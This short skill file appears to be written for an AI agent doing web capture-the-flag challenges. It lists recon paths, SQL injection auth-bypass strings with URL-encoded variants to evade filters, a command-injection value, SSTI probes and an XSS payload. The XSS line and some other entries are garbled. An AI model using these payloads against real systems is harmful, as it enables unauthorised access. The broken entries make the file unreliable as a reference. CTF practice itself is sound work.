---
name: CTF skills
description: The skills for web CTF challenges
---

# Common reconnaissance techniques
- Common paths: `/robots.txt`, `/admin`, `apt`, `/.git`, `/.env`

# SQL Injection
```
' OR '1'='1    # Common auth bypass
# URL encode of ' OR '1'='1 to bypass character black lists
%27%20%4f%52%20%27%31%27%3d%27%31

' OR 1=1 --    # Comment terminate
# URL encode of ' OR 1=1 -- to bypass character black lists
%27%20%4f%52%20%31%3d%31%20%2d%2d
```

# Command Injection
```
; ls   # use ';' to execute ls 
```
# SSTI (Server Side Template Injection)
Test the template engine through the following payloads:
```
{{7+7}}    # Jinja
<%=7*7%>   # ERB
```

# SSRF (Server Side Request Forgery)

# XSS (Cross Site Scripting)
```
<img=xxxxx, onerror=alret('XSS')>
```

# JSFUCK
- Delete the last "()"
